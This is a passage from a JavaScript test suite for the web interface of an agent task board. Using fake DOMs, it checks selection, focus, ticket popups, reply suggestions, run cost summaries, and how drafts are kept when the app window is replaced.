  assert.notEqual(p.context.document.activeElement, p.nodes.get('detail-title'), 'a live update does not steal focus');
});

test('wide: clicking a row shows it in the pane; only keyboard activation moves focus there', () => {
  const p = page('#t=test-token', { wide: true });
  receive(p, paneItems());
  clickRow(p, 'cccccc');
  assert.equal(p.nodes.get('detail-title').textContent, 'Queued task');
  assert.equal(current(p, 'cccccc'), 'true');
  assert.equal(current(p, 'bbbbbb'), 'false');
  assert.notEqual(p.context.document.activeElement, p.nodes.get('detail-title'), 'a mouse click keeps focus in the list');
  vm.runInContext(`rows.get('aaaaaa').closest = selector => selector === 'li.row' ? rows.get('aaaaaa') : null;
    $('open').listeners.keydown({ target: rows.get('aaaaaa'), key: 'Enter', preventDefault() {} })`, p.context);
  assert.equal(p.nodes.get('detail-title').textContent, 'Agent task');
  assert.equal(p.context.document.activeElement, p.nodes.get('detail-title'), 'Enter on a row moves focus to the pane');
});

test('wide: the chosen item survives live snapshots and falls back when it disappears', () => {
  const p = page('#t=test-token', { wide: true });
  receive(p, paneItems());
  clickRow(p, 'cccccc');
  p.nodes.get('reply-text').value = 'draft for C';
  p.nodes.get('reply-text').listeners.input();
  receive(p, [{ id: 'dddddd', title: 'New first', status: 'waiting', done: false, events: [], notes: [] }, ...paneItems()]);
  assert.equal(p.nodes.get('detail-title').textContent, 'Queued task', 'a new stop item does not take over the pane');
  assert.equal(p.nodes.get('reply-text').value, 'draft for C');
  receive(p, paneItems().filter(item => item.id !== 'cccccc'));
  assert.equal(p.nodes.get('detail-title').textContent, 'Stop here');
  assert.equal(p.nodes.get('detail-gone').hidden, true);
  receive(p, []);
  assert.equal(p.nodes.get('detail').dataset.empty, 'true', 'an empty list shows the empty pane');
});

test('narrow keeps the modal; resizing moves the selection between modal and pane', () => {
  const p = page('#t=test-token', { wide: false });
  receive(p, paneItems());
  const dialog = p.nodes.get('detail');
  assert.equal(dialog.open, undefined, 'narrow screens do not open Details by themselves');
  clickRow(p, 'cccccc');
  assert.equal(dialog.open, undefined, 'a narrow row click does not open Details');
  vm.runInContext(`openDetail('cccccc')`, p.context);
  assert.equal(dialog.modal, true);
  p.setWide(true);
  assert.equal(dialog.open, true);
  assert.equal(dialog.modal, false, 'no modal stays over the two panes');
  assert.equal(p.nodes.get('detail-title').textContent, 'Queued task');
  p.setWide(false);
  assert.equal(dialog.open, false, 'the pane closes on a narrow screen');
  p.setWide(true);
  assert.equal(p.nodes.get('detail-title').textContent, 'Queued task', 'the selection is kept');
});

test('single window: a newer tray window asks older ones to close; its own or an older message does not', () => {
  const p = page();
  const channels = [];
  let closed = 0;
  p.context.close = () => { closed++; };
  p.context.FakeChannel = class {
    constructor(name) { this.name = name; this.listeners = []; channels.push(this); }
    addEventListener(type, listener) { if (type === 'message') this.listeners.push(listener); }
    // Like BroadcastChannel: every other channel of the same name receives it, the sender does not.
    postMessage(data) { for (const other of channels) if (other !== this && other.name === this.name) for (const fn of other.listeners) fn({ data }); }
  };
  const older = vm.runInContext('singleWindow(FakeChannel, true)', p.context);
  assert.equal(older.name, 'sdlc-todo-board');
  assert.equal(closed, 0, 'the first page stays');
  vm.runInContext('singleWindow(FakeChannel, true)', p.context);
  assert.equal(closed, 1, 'the older page closes when a newer one opens');
  for (const fn of older.listeners) fn({ data: { type: 'board-open', at: 0 } });
  assert.equal(closed, 1, 'a message from before this page was born is ignored');
  assert.equal(vm.runInContext('singleWindow(undefined, true)', p.context), null, 'no BroadcastChannel: nothing happens');
  // A page that is not a tray window neither announces itself nor closes.
  assert.equal(vm.runInContext('singleWindow(FakeChannel, false)', p.context), null);
  assert.equal(vm.runInContext('appWindow', p.context), false, 'no app=1 in the fragment');
  assert.equal(channels.length, 2);
  // An unsent draft or a request in flight keeps the older window open.
  vm.runInContext(`drafts.set('x', { reply: 'half an answer', words: '', seed: '' })`, p.context);
  vm.runInContext('singleWindow(FakeChannel, true)', p.context);
  assert.equal(closed, 1, 'a draft keeps the window');
  vm.runInContext(`drafts.clear(); todoPage.addBusyCheck(() => true)`, p.context);
  vm.runInContext('singleWindow(FakeChannel, true)', p.context);
  assert.equal(closed, 1, 'a busy view keeps the window');
});

test('single window: only a fragment with app=1 marks a tray window; the token is read the same', () => {
  const app = page('#t=0123456789abcdef0123456789abcdef&app=1');
  assert.equal(vm.runInContext('appWindow', app.context), true);
  assert.equal(vm.runInContext('token', app.context), '0123456789abcdef0123456789abcdef');
  assert.equal(vm.runInContext('appWindow', page('#t=0123456789abcdef0123456789abcdef').context), false);
});

test('board hook: views subscribe to snapshots and read the feed the server sent', () => {
  const p = page();
  vm.runInContext(`
    var calls = 0;
    todoPage.subscribe(() => calls++);
    apply({ items: [], file: '/tmp/todo.md', feed: { source: 'line' }, feedError: '' });
  `, p.context);
  assert.equal(vm.runInContext('calls', p.context), 1);
  assert.equal(vm.runInContext('todoPage.feed.source', p.context), 'line');
  vm.runInContext(`apply({ items: [], file: '/tmp/todo.md' })`, p.context);
  assert.equal(vm.runInContext('todoPage.feed.source', p.context), 'line', 'a snapshot without a feed field keeps the feed');
  vm.runInContext(`apply({ items: [], file: '/tmp/todo.md', feed: null, feedError: 'feed is not valid JSON' })`, p.context);
  assert.equal(vm.runInContext('todoPage.feed', p.context), null);
  assert.equal(vm.runInContext('todoPage.feedError', p.context), 'feed is not valid JSON');
  assert.equal(vm.runInContext('calls', p.context), 3);
});

// The board (board.js) in its own VM over a fake DOM, reading state and acting through the list page's todoPage.
const boardSource = readFileSync(new URL('../todo/page/board.js', import.meta.url), 'utf8');
function boardPage(p, globals = {}) {
  const nodes = new Map(), docListeners = {}, winListeners = {}, opened = [];
  const make = () => {
    const n = {
      dataset: {}, value: '', hidden: false, textContent: '', title: '', elements: [], children: [], attributes: {}, listeners: {},
      style: { props: {}, setProperty(name, value) { this.props[name] = value; }, removeProperty(name) { delete this.props[name]; } },
      offsetWidth: 0, offsetHeight: 0, clientWidth: 0, classOps: [],
      classList: { contains() { return false; }, toggle(name) { n.classOps.push(['toggle', name]); }, add(name) { n.classOps.push(['add', name]); }, remove(name) { n.classOps.push(['remove', name]); } },
      addEventListener(type, fn) { this.listeners[type] = fn; },
      setAttribute(name, value) { this.attributes[name] = String(value); }, toggleAttribute() {},
      getAttribute(name) { return this.attributes[name] ?? null; }, hasAttribute(name) { return name in this.attributes; },
      removeAttribute(name) { delete this.attributes[name]; },
      querySelector: () => make(), querySelectorAll: () => [], matches: () => false, closest: () => null, contains: () => false,
      getClientRects: () => [{}], getBoundingClientRect: () => ({ left: 100, top: 100, right: 180, bottom: 136, width: 80, height: 36 }),
      focus() { context.document.activeElement = this; }, scrollIntoView() {}, click() { this.listeners.click?.({}); },
      requestSubmit() { this.listeners.submit?.({ preventDefault() {} }); }, showModal() { this.open = true; },
      append(...children) { this.children.push(...children); }, replaceChildren(...children) { this.children = children; },
      insertBefore(child, before) { const at = before ? this.children.indexOf(before) : -1; this.children.splice(at < 0 ? this.children.length : at, 0, child); },
      remove() {}, get lastElementChild() { return this.children.at(-1); }
    };
    return n;
  };
  const node = id => { if (!nodes.has(id)) nodes.set(id, make()); return nodes.get(id); };
  const rootStyle = { props: {}, setProperty(name, value) { this.props[name] = value; }, removeProperty(name) { delete this.props[name]; } };
  const context = vm.createContext({
    todoPage: p.context.todoPage,
    document: { getElementById: node, createElement: () => make(), createTextNode: text => ({ textContent: text }),
      addEventListener(type, fn) { (docListeners[type] ||= []).push(fn); },
      documentElement: { style: rootStyle }, body: { dataset: {}, classList: { add() {}, remove() {} }, append() {} }, activeElement: null },
    matchMedia: () => ({ matches: false, addEventListener() {} }), getComputedStyle: () => ({ fontSize: '16px' }),
    localStorage: p.context.localStorage, ResizeObserver: class { observe() {} },
    screen: { availWidth: 1440, availHeight: 900, availLeft: 0, availTop: 0 }, innerWidth: 1440, innerHeight: 900,
    addEventListener(type, fn) { winListeners[type] = fn; },
    open(url, name, features) { const win = { url, name, features, closed: false, focus() {}, location: { href: url } }; opened.push(win); return win; },
    setTimeout, clearTimeout, setInterval() {}, clearInterval() {}, Intl, Date,
    ...i18n, ...status, ...askModule, ...globals
  });
  context.window = context;
  vm.runInContext(
    boardSource
      .replace(/^import .* from '\.\/(?:i18n|status|ask)\.m?js';$/gm, '')
      .replaceAll("import('./markdown.js')", 'Promise.resolve({ renderMarkdown: text => text, addCopyButtons() {} })'),
    context
  );
  const key = (name, extra = {}) => {
    const event = { key: name, target: context.document.body, prevented: false, preventDefault() { this.prevented = true; }, stopPropagation() {}, ...extra };
    for (const fn of docListeners.keydown || []) fn(event);
    return event;
  };
  return { context, nodes, docListeners, winListeners, opened, rootStyle, key };
}
const boardItems = (p, list) => { p.context.boardItems = list; vm.runInContext('items = boardItems', p.context); };

test('strip: an app whose server is older than the kit folder asks to be reinstalled', () => {
  const p = page();
  const b = boardPage(p);
  const strip = kit => {
    vm.runInContext(`apply(${JSON.stringify({ items: [], file: '/tmp/todo.md', ...(kit === undefined ? {} : { kit }) })})`, p.context);
    vm.runInContext('render()', b.context);
    const box = b.nodes.get('feed-status');
    // A hidden box keeps its last words, as for the feed; only what shows counts. The list's header says the same.
    const list = p.nodes.get('kit-stale');
    assert.equal(list.hidden ? '' : list.textContent, box.hidden ? '' : box.children.at(-1).textContent);
    return box.hidden ? [true] : [false, box.children.map(node => node.textContent)];
  };
  assert.deepEqual(strip({ running: '3.12.1', disk: '3.12.1' }), [true]);
  const words = p.context.todoPage.t('kit.stale', { running: '3.12.0', disk: '3.12.1' });
  assert.deepEqual(strip({ running: '3.12.0', disk: '3.12.1' }), [false, [words]]);
  assert.deepEqual(strip(undefined), [false, [words]], 'a snapshot without the field keeps the last one');
  assert.deepEqual(strip({ running: '3.12.0', disk: '' }), [true], 'an unreadable kit folder says nothing');
  assert.deepEqual(strip(null), [true], 'an older server sends nothing to compare');
  const restart = p.context.todoPage.t('kit.staleServe', { running: '3.12.0', disk: '3.12.1' });
  assert.deepEqual(strip({ running: '3.12.0', disk: '3.12.1', server: 'serve' }), [false, [restart]], '`serve` is restarted, not reinstalled');
});
const recentAt = () => {
  const d = new Date(Date.now() - 3600_000);
  const pad = n => String(n).padStart(2, '0');
  return `${d.getFullYear()}-${pad(d.getMonth() + 1)}-${pad(d.getDate())} ${pad(d.getHours())}:${pad(d.getMinutes())}`;
};
const askItem = (id, version, suggest, extra = {}) => ({ id, version, title: `T-${id} question`, done: false, status: 'waiting', waiting: 'which one?',
  suggest, project: '', link: null, sdlc: null, others: '', brief: '', repos: [], choices: [], pick: null, run: '', pin: false,
  events: [{ at: recentAt(), who: 'agent', what: 'waiting — which one?' }], notes: [], ...extra });

test('board suggest: the answer box starts with the suggestion; an edit stays, a new suggestion replaces an unedited one', () => {
  const p = page('#t=test-token');
  boardItems(p, [askItem('aaaaaa', 'v1', '조치했어요'), askItem('bbbbbb', 'v1', 'B안')]);
  const b = boardPage(p);
  const field = b.nodes.get('panel-reply-text');
  const keyOf = id => vm.runInContext(`render(); cards.find(card => card.target.id === '${id}').key`, b.context);
  vm.runInContext(`select('${keyOf('aaaaaa')}', false)`, b.context);
  assert.equal(field.value, '조치했어요', 'fill');
  boardItems(p, [askItem('aaaaaa', 'v2', '다시 확인'), askItem('bbbbbb', 'v1', 'B안')]);
  vm.runInContext('render()', b.context);
  assert.equal(field.value, '다시 확인', 'a newer suggestion replaces an unedited one');
  field.value = '내 답';
  field.listeners.input();
  boardItems(p, [askItem('aaaaaa', 'v3', '세 번째'), askItem('bbbbbb', 'v1', 'B안')]);
  vm.runInContext('render()', b.context);
  assert.equal(field.value, '내 답', 'an edit is never overwritten');
  vm.runInContext(`select('${keyOf('bbbbbb')}', false)`, b.context);
  assert.equal(field.value, 'B안', 'another card shows its own suggestion');
  vm.runInContext(`select('${keyOf('aaaaaa')}', false)`, b.context);
  assert.equal(field.value, '내 답', 'switching cards keeps each card\'s draft');
});

test('board suggest: a done item fills nothing, and an unedited suggestion never keeps the window', () => {
  const p = page(); // no token: no load in flight, which would count as busy on its own
  boardItems(p, [askItem('cccccc', 'v1', '조치했어요', { done: true, status: 'done',
    events: [{ at: recentAt(), who: 'human', what: 'done' }] }), askItem('dddddd', 'v1', '네')]);
  const b = boardPage(p);
  const field = b.nodes.get('panel-reply-text');
  const keyOf = id => vm.runInContext(`render(); cards.find(card => card.target.id === '${id}').key`, b.context);
  vm.runInContext(`select('${keyOf('cccccc')}', false)`, b.context);
  assert.equal(field.value, '', 'done-empty');
  vm.runInContext(`select('${keyOf('dddddd')}', false)`, b.context);
  assert.equal(field.value, '네');
  const busy = () => vm.runInContext('busyChecks.some(check => check())', p.context);
  assert.equal(busy(), false, 'a suggestion the person did not touch is not an unsent draft');
  field.value = '아니요';
  field.listeners.input();
  assert.equal(busy(), true, 'an edited answer keeps the window');
});

const runAt = (hour, extra = {}) => ({ key: `T-${hour}`, label: 'run', outcome: 'ok',
  startedAt: new Date(new Date().setHours(hour, 0, 0, 0)).toISOString(), endedAt: new Date(new Date().setHours(hour, 30, 0, 0)).toISOString(), ...extra });
function runsBoard(runs, lang = 'en') {
  const p = page('#t=test-token');
  if (lang !== 'en') vm.runInContext(`setLanguage('${lang}')`, p.context);
  p.context.boardFeed = { runs };
  vm.runInContext('feed = boardFeed', p.context);
  const b = boardPage(p);
  vm.runInContext(`chosenView = 'runs'; render()`, b.context);
  const clock = ms => new Intl.DateTimeFormat(lang, { hour: '2-digit', minute: '2-digit', hourCycle: 'h23' }).format(ms);
  return { titles: b.nodes.get('runs-track').children.map(bar => bar.title), summary: b.nodes.get('runs-summary').textContent,
    span: run => `${clock(Date.parse(run.startedAt))}–${clock(Date.parse(run.endedAt))}` };
}

test('board runs: a feed without cost or tokens renders exactly as before', () => {
  const run = runAt(9);
  const view = runsBoard([run]);
  assert.deepEqual(view.titles, [`${view.span(run)} · Done`]);
  assert.equal(view.summary, '08:00–19:00 · done 1 · failed 0 · no result 0');
});

test('board runs: a run\'s cost and tokens join its title; the day sums the known cost', () => {
  const runs = [runAt(9, { costUsd: 0.951, tokens: 961234 }), runAt(11, { costUsd: 2, tokens: null })];
  const en = runsBoard(runs);
  assert.deepEqual(en.titles, [`${en.span(runs[0])} · Done · $0.95 · 961K tokens`, `${en.span(runs[1])} · Done · $2.00`]);
  assert.equal(en.summary, '08:00–19:00 · done 2 · failed 0 · no result 0 · cost $2.95');
  const ko = runsBoard(runs, 'ko');
  assert.equal(ko.titles[0], `${ko.span(runs[0])} · 완료 · $0.95 · 96만 토큰`);
  assert.match(ko.summary, / · 비용 \$2\.95$/);
});

test('board runs: some runs without a cost mark the day sum as partial; junk values count as unknown', () => {
  const runs = [runAt(9, { costUsd: 1.5 }), runAt(11, { costUsd: null, tokens: 5000 }), runAt(13, { costUsd: '3', tokens: 1.5 })];
  const en = runsBoard(runs);
  assert.deepEqual(en.titles, [`${en.span(runs[0])} · Done · $1.50`, `${en.span(runs[1])} · Done · 5K tokens`, `${en.span(runs[2])} · Done`]);
  assert.match(en.summary, / · cost \$1\.50 · some cost unknown$/);
  assert.match(runsBoard(runs, 'ko').summary, / · 비용 \$1\.50 · 일부 비용 모름$/);
});

// ---------- v3.3.4: ticket popup at the left, panel stays right; v3.3.3: keys, Enter to send, tooltips ----------
const linked = (id, extra = {}) => askItem(id, 'v1', '', { link: { label: `T-${id}`, url: `https://tracker.invalid/browse/T-${id}` }, ...extra });
function selectedBoard(list) {
  const p = page('#t=test-token');
  boardItems(p, list);
  const b = boardPage(p);
  const keyOf = id => vm.runInContext(`render(); cards.find(card => card.target.id === '${id}').key`, b.context);
  vm.runInContext(`select('${keyOf(list[0].id)}', false)`, b.context);
  // What was sent, once the answer waiting out its undo has gone too.
  const sent = () => { vm.runInContext('flushHeld()', b.context); return requested(p); };
  return { p, b, sent, view: b.nodes.get('board-view') };
}
const requested = p => p.requests.filter(r => r.url === '/api/item').map(r => JSON.parse(r.options.body));

const features = win => Object.fromEntries(win.features.split(',').map(pair => pair.split('=')));

test('ticket: the popup docks to the screen\'s left edge at 45% width and full height', () => {
  const { b } = selectedBoard([linked('aaaaaa')]);
  Object.assign(b.context.screen, { availWidth: 1440, availHeight: 875, availLeft: -1440, availTop: 25 });
  b.nodes.get('panel').offsetWidth = 400;
  assert.equal(b.key('t').prevented, true, 't opens the ticket');
  assert.equal(b.opened.length, 1);
  assert.equal(b.opened[0].name, 'sdlc-ticket');
  assert.deepEqual(features(b.opened[0]), { popup: 'yes', width: '648', height: '875', left: '-1440', top: '25' },
    'left = availLeft, top = availTop, 45% of the width, full available height');
});

test('ticket: a panel wider than 55% of the screen shrinks the popup so both fit, never below 480px', () => {
  const widthFor = (screenWidth, panelWidth) => {
    const { b } = selectedBoard([linked('aaaaaa')]);
    Object.assign(b.context.screen, { availWidth: screenWidth, availLeft: 0, availTop: 0 });
    b.nodes.get('panel').offsetWidth = panelWidth;
    b.key('t');
    return features(b.opened[0]);
  };
  assert.equal(widthFor(1440, 600).width, '648', 'a common panel leaves 45%');
  assert.equal(widthFor(1440, 900).width, '524', 'screen less the panel less a 16px gap');
  assert.equal(widthFor(1440, 1100).width, '480', 'the minimum');
  assert.equal(widthFor(1440, 900).left, '0');
});

test('ticket: the panel never moves when the ticket opens, follows or closes', () => {
  const { p, b, view } = selectedBoard([linked('aaaaaa'), linked('bbbbbb')]);
  const panel = b.nodes.get('panel'), handle = b.nodes.get('panel-resize');
  const side = () => ({ dock: view.dataset.dock, viewClasses: view.classOps.length, panelClasses: panel.classOps.length,
    handleClasses: handle.classOps.length, cap: view.style.props['--panel-cap'] });
  const before = side();
  assert.equal(before.dock, undefined);
  b.key('t');
  assert.deepEqual(side(), before, 'opening changes no attribute or class on the panel');
  b.key('j');
  assert.equal(b.opened[0].location.href, 'https://tracker.invalid/browse/T-bbbbbb', 'the popup follows the selection');
  b.opened[0].closed = true;
  boardItems(p, [linked('aaaaaa', { version: 'v2' }), linked('bbbbbb')]);
  vm.runInContext('render()', b.context);
  b.key('t');
  assert.equal(b.opened.length, 2, 'a closed popup opens again');
  assert.equal(features(b.opened[1]).left, '0');
  assert.equal(view.dataset.dock, undefined, 'closing and reopening never docks the panel');
});

test('ticket: in the tray app\'s window the page asks the app (window.ipc) and opens no popup', () => {
  const { b } = selectedBoard([linked('aaaaaa'), linked('bbbbbb'), askItem('cccccc', 'v1', '')]);
  const posts = [];
  b.context.ipc = { postMessage(message) { posts.push(message); } };
  b.key('j');
  assert.deepEqual(posts, [], 'no ticket opened yet: a selection asks for nothing');
  b.key('k');
  assert.equal(b.key('t').prevented, true);
  assert.deepEqual(posts, ['{"open":"https://tracker.invalid/browse/T-aaaaaa"}'], 'exactly one message, the open');
  b.key('t');
  assert.equal(posts[1], '{"open":"https://tracker.invalid/browse/T-aaaaaa"}', 'the same ticket again asks again (Chrome brings it back)');
  b.key('j');
  assert.equal(posts[2], '{"follow":"https://tracker.invalid/browse/T-bbbbbb"}', 'the selection follows');
  b.key('j');
  assert.equal(posts.length, 3, 'an item without a ticket moves nothing');
  b.nodes.get('panel-ticket').click();
  assert.equal(posts.length, 3, 'the button on an item without a ticket does nothing');
  assert.equal(b.opened.length, 0, 'never window.open in the app');
});

test('ticket: the app\'s shell (todoApp) is asked before window.ipc, and opens no popup', () => {
  const { b } = selectedBoard([linked('aaaaaa', { waiting: 'see https://tracker.invalid/browse/T-9, then pick' }), linked('bbbbbb')]);
  const asks = [];
  b.context.todoApp = { ticket: async (url, follow) => { asks.push([url.split('/').pop(), follow]); } };
  b.context.ipc = { postMessage() { throw new Error('the shell\'s own channel is not for tickets'); } };
  b.key('t');
  b.nodes.get('panel-tickets').children[0].click();
  b.key('j');
  assert.deepEqual(asks, [['T-aaaaaa', false], ['T-9', false], ['T-bbbbbb', true]], 'the link, another ticket in the question, then the selection');
  assert.equal(b.opened.length, 0);
});

test('ticket: top ticket label opens the ticket without duplicating it in tags, while unlinked [tag] stays static', () => {
  const { b } = selectedBoard([
    linked('aaaaaa', { waiting: 'see https://tracker.invalid/browse/T-9, then pick' }),
    askItem('cccccc', 'v1', '', { title: '[설정] 테스트' })
  ]);
  const asks = [];
  b.context.todoApp = { ticket: async (url, follow) => { asks.push([url.split('/').pop(), follow]); } };
  const primary = b.nodes.get('panel-ticket');
  assert.equal(primary.hidden, false);
  assert.equal(primary.textContent, 'T-aaaaaa ↗');
  assert.ok(primary.attributes['aria-label']?.includes('T-aaaaaa'));
  assert.ok(vm.runInContext(`tipText(document.getElementById('panel-ticket'))`, b.context).includes('(T)'), 'tooltip keeps (T) even when key contains T');
  assert.ok(!b.nodes.get('panel-tags').children.some(child => child.textContent === 'T-aaaaaa'), 'no duplicate static key tag');
  primary.click();
  const extra = b.nodes.get('panel-tickets').children[0];
  assert.equal(extra.textContent, 'T-9 ↗');
  extra.click();
  assert.deepEqual(asks, [['T-aaaaaa', false], ['T-9', false]]);
  b.key('j');
  assert.equal(primary.hidden, true);
  assert.equal(primary.attributes['aria-label'], undefined);
  assert.equal(b.nodes.get('panel-tags').children[0].textContent, '설정');
});

test('fix: a request whose agent did not start shows one notice, on the board and in the list', async () => {
  const blocked = askItem('aaaaaa', 'v1', '', { status: 'blocked', waiting: '', sdlc: { slug: 's', phase: 'build', state: 'BLOCKED', action: 'broken' } });
  for (const [launch, toast, notice] of [['failed: no such command', '', 'no such command'], ['started', 'fix.started', ''], ['queued', 'fix.queued', '']]) {
    const { p, b } = selectedBoard([blocked]);
    const words = key => p.context.todoPage.t(key);
    const errors = [], said = [];
    p.context.todoPage.api = async () => ({ launch });
    p.context.todoPage.showError = error => errors.push(error);
    p.context.todoPage.announce = text => said.push(text);
    const box = b.context.document.getElementById('toast');
    await b.nodes.get('panel-fix').listeners.click();
    assert.equal(box.textContent, toast && words(toast), `${launch}: the board's toast`);
    assert.deepEqual(said, toast ? [words(toast)] : []);
    assert.equal(errors.length, notice ? 1 : 0);
    if (notice) assert.match(errors[0], /no such command/);

    const l = page('#t=test-token', { fetch: async url => url === '/api/items' ? new Promise(() => {}) : { ok: true, text: async () => JSON.stringify({ launch }) } });
    const told = [];
    l.context.told = told;
    vm.runInContext('announce = text => told.push(text)', l.context);
    l.context.blocked = blocked;
    await vm.runInContext('fixButton(blocked)', l.context).listeners.click();
    assert.deepEqual(told, toast ? [words(toast)] : []);
    assert.equal(l.context.document.getElementById('error').hidden, !notice, `${launch}: the list's notice`);
  }
});

// A page in the app's window: todoApp answers, and the board's part is there (a stand-in carrier).
async function appPage(list, { state = {}, calls = [], board = null } = {}) {
  const own = { memos: {}, size: 100, sizes: [80, 160], font: '', fonts: [], terminal: true, follows: true, error: null, carried: null, view: null, ...state };
  const p = page('#t=test-token', { source: source.replace('const shell = globalThis.todoApp;', 'const shell = globalThis.shellStub;')
    .replace('let token = ', 'globalThis.shellStub = globalThis.process ? null : makeShell();\nlet token = ').replace('makeShell()', `({
      state: async () => JSON.parse(${JSON.stringify(JSON.stringify(own))}),
      saveMemo: async (id, text) => { sink.push(['memo', id, text]); }, saveView: (size, font) => viewAnswer(size, font),
      openTerminal: async (id, command) => openAnswer(id, command), unsent: async now => { sink.push(['unsent', now]); }, quit: async () => { sink.push(['quit']); } })`)
    .replace("const $ = id =>", "const sink = []; let viewAnswer = async (...a) => { sink.push(['view', ...a]); }, openAnswer = () => true; const CustomEvent = class { constructor(type, init) { this.type = type; this.detail = init.detail; } }; const dispatchEvent = event => sink.push([event.type, event.detail]);\nconst $ = id =>") });
  Object.assign(p.context, { getComputedStyle: () => ({ fontFamily: 'system-ui' }) });
  p.context.document.documentElement.style = {};
  p.context.document.body = {};
  p.context.list = list;
  p.context.boardStub = board || { take: () => ({}), put() {} };
  const json = code => JSON.parse(vm.runInContext(`JSON.stringify(${code})`, p.context));
  const snapshot = () => vm.runInContext('apply({ items: list })', p.context);
  await new Promise(resolve => setTimeout(resolve, 0));
  return { p, json, snapshot, run: code => vm.runInContext(code, p.context), calls: () => json('sink'),
    board: () => vm.runInContext("todoPage.addCarrier('board', boardStub)", p.context), tick: () => new Promise(resolve => setTimeout(resolve, 0)) };
}
const plain = (id, extra = {}) => askItem(id, 'v1', '', extra);

test('app: what was typed goes to the next page: replies, approval words, a new item, a memo not yet written', async () => {
  const items = [plain('aaaaaa'), plain('bbbbbb')];
  const first = await appPage(items);
  first.board();
  first.snapshot();
  first.run("drafts.set('aaaaaa', { reply: '답 쓰는 중', words: '승인 말', seed: '', replyVersion: 'v1' }); drafts.set('bbbbbb', { reply: 'suggested', words: '', seed: 'suggested' }); addText.value = '새 일'; own.memos.bbbbbb = '내 메모'; memoSaving.add('bbbbbb');");
  const held = first.json('todoPage.carry()');
  assert.deepEqual(held.list.drafts.map(([id]) => id), ['aaaaaa'], 'an unedited suggestion is not the person\'s words');
  assert.equal(held.idle, 1e9, 'nobody typed here');
  const taken = [];
  const next = await appPage(items, { state: { carried: { ...held, board: { view: 'list' } } }, board: { take: () => ({}), put: held => taken.push(held) } });
  next.snapshot();
  assert.equal(next.run("drafts.has('aaaaaa')"), false, 'waits for the board\'s part');
  next.board();
  await next.tick();
  assert.deepEqual(next.json("drafts.get('aaaaaa')"), { reply: '답 쓰는 중', words: '승인 말', seed: '', replyVersion: 'v1' });
  assert.equal(next.run('addText.value'), '새 일');
  assert.deepEqual(next.calls().filter(call => call[0] === 'memo'), [['memo', 'bbbbbb', '내 메모']]);
  assert.deepEqual(JSON.parse(JSON.stringify(taken)), [{ view: 'list' }]);
  assert.equal(next.run('todoPage.busy()'), true);
  next.run('todoPage.addCarrier(\'other\', boardStub)');
  assert.equal(taken.length, 1, 'taken up once');
});

test('app: words for items that went away are all shown in one notice that stays and keeps the window', async () => {
  const next = await appPage([plain('bbbbbb')], { state: { carried: { list: { drafts: [['aaaaaa', { reply: '첫 답', words: '', seed: '' }], ['cccccc', { reply: '둘째 답', words: '', seed: '' }]], edits: [{ id: 'dddddd', text: '새 이름' }, { id: 'eeeeee', text: '또 다른 이름' }] } } } });
  next.board();
  next.snapshot();
  const text = () => next.p.nodes.get('error-text').textContent;
  assert.match(text(), /첫 답 \/ 둘째 답 \/ 새 이름 \/ 또 다른 이름/);
  next.run("source = null; connect()");
  next.run('for (const [type, fn] of Object.entries(lastStream.listeners)) if (type === "open") fn()');
  assert.equal(next.p.nodes.get('error').hidden, false, 'the stream opening keeps the notice');
  next.run("showError('later failure')");
  assert.match(text(), /첫 답/, 'a later notice does not cover them');
  assert.equal(next.run('todoPage.busy()'), true, 'quitting or closing asks first');
  assert.deepEqual(next.json('todoPage.carry().list.lost'), ['첫 답', '둘째 답', '새 이름', '또 다른 이름'], 'and another replacement takes them along');
  next.p.nodes.get('error-dismiss').listeners.click();
  assert.equal(next.run('lost.length'), 0);
  assert.equal(next.run('todoPage.busy()'), false);
});

test('app: every rename being typed goes along', async () => {
  const first = await appPage([plain('aaaaaa'), plain('bbbbbb')]);
  first.board();
  first.snapshot();
  const editing = id => ({ dataset: { id }, querySelector: () => ({ value: `name of ${id}` }) });
  first.p.context.document.querySelectorAll = selector => selector === 'li.row.editing' ? [editing('aaaaaa'), editing('bbbbbb')] : [];
  assert.deepEqual(first.json('todoPage.carry().list.edits'), [{ id: 'aaaaaa', text: 'name of aaaaaa' }, { id: 'bbbbbb', text: 'name of bbbbbb' }]);
});

test('board: no key acts behind a dialog, the quit and delete questions included', () => {
  const { b, sent } = selectedBoard([askItem('aaaaaa', 'v1', '', { choices: ['yes', 'no'] })]);
  for (const id of ['delete-confirm', 'keys-help', 'view-settings', 'run-confirm']) {
    b.context.document.getElementById(id).open = true;
    assert.equal(b.key('1').prevented, false, id);
    b.context.document.getElementById(id).open = false;
  }
  assert.equal(sent().length, 0);
  b.key('1');
  assert.deepEqual(sent().map(body => body.text), ['yes'], 'and acts once none is open');
});

test('app: words handed over and not yet taken up count as unsent and go on unchanged', async () => {
  const held = { list: { add: '새 일', drafts: [] }, board: { view: 'board' } };
  const next = await appPage([plain('aaaaaa')], { state: { carried: held } });
  assert.equal(next.run('todoPage.busy()'), true, 'before the first list');
  assert.deepEqual(next.json('todoPage.carry()'), { ...held, idle: 1e9 });
});

test('app: the board takes its replies, note, selection and view along', () => {
  const list = [askItem('aaaaaa', 'v1', ''), askItem('bbbbbb', 'v1', '')];
  const p2 = page('#t=test-token');
  boardItems(p2, list);
  let mine;
  p2.context.todoPage.addCarrier = (name, value) => { mine = value; };
  const b2 = boardPage(p2);
  const held = { drafts: [['aaaaaa', { reply: '보드 답', seed: '' }], ['gone00', { reply: '사라진 답', seed: '' }]], note: { id: 'aaaaaa', text: '승인 메모' }, selected: vm.runInContext("cards = boardCards(page.items, page.feed, Date.now()); cards.find(card => card.target.id === 'aaaaaa').key", b2.context), view: 'board' };
  const shown = [];
  p2.context.todoPage.lostWords = text => shown.push(text);
  mine.put(held);
  assert.equal(b2.nodes.get('panel-reply-text').value, '보드 답');
  assert.equal(b2.nodes.get('panel-note').value, '승인 메모');
  assert.deepEqual(shown, ['사라진 답']);
  const again = JSON.parse(JSON.stringify(mine.take()));
  assert.deepEqual([again.drafts.map(([id]) => id), again.note, again.view], [['aaaaaa'], { id: 'aaaaaa', text: '승인 메모' }, 'board']);
});

test('app: the shell is told when something is unsent; Quit then asks, and only Quit anyway quits', async () => {
  const a = await appPage([plain('aaaaaa')]);
  a.board();
  a.snapshot();
  a.run("drafts.set('aaaaaa', { reply: 'x', words: '', seed: '' }); tellUnsent(); tellUnsent(); drafts.clear(); tellUnsent();");
  assert.deepEqual(a.calls().filter(call => call[0] === 'unsent'), [['unsent', false], ['unsent', true], ['unsent', false]], 'once per change');
  const dialog = a.p.nodes.get('delete-confirm');
  assert.equal(a.run('todoPage.askQuit()'), true);
  await a.tick();
  assert.equal(dialog.open, true);
  assert.equal(a.run('todoPage.askQuit()'), true, 'asking twice shows one question');
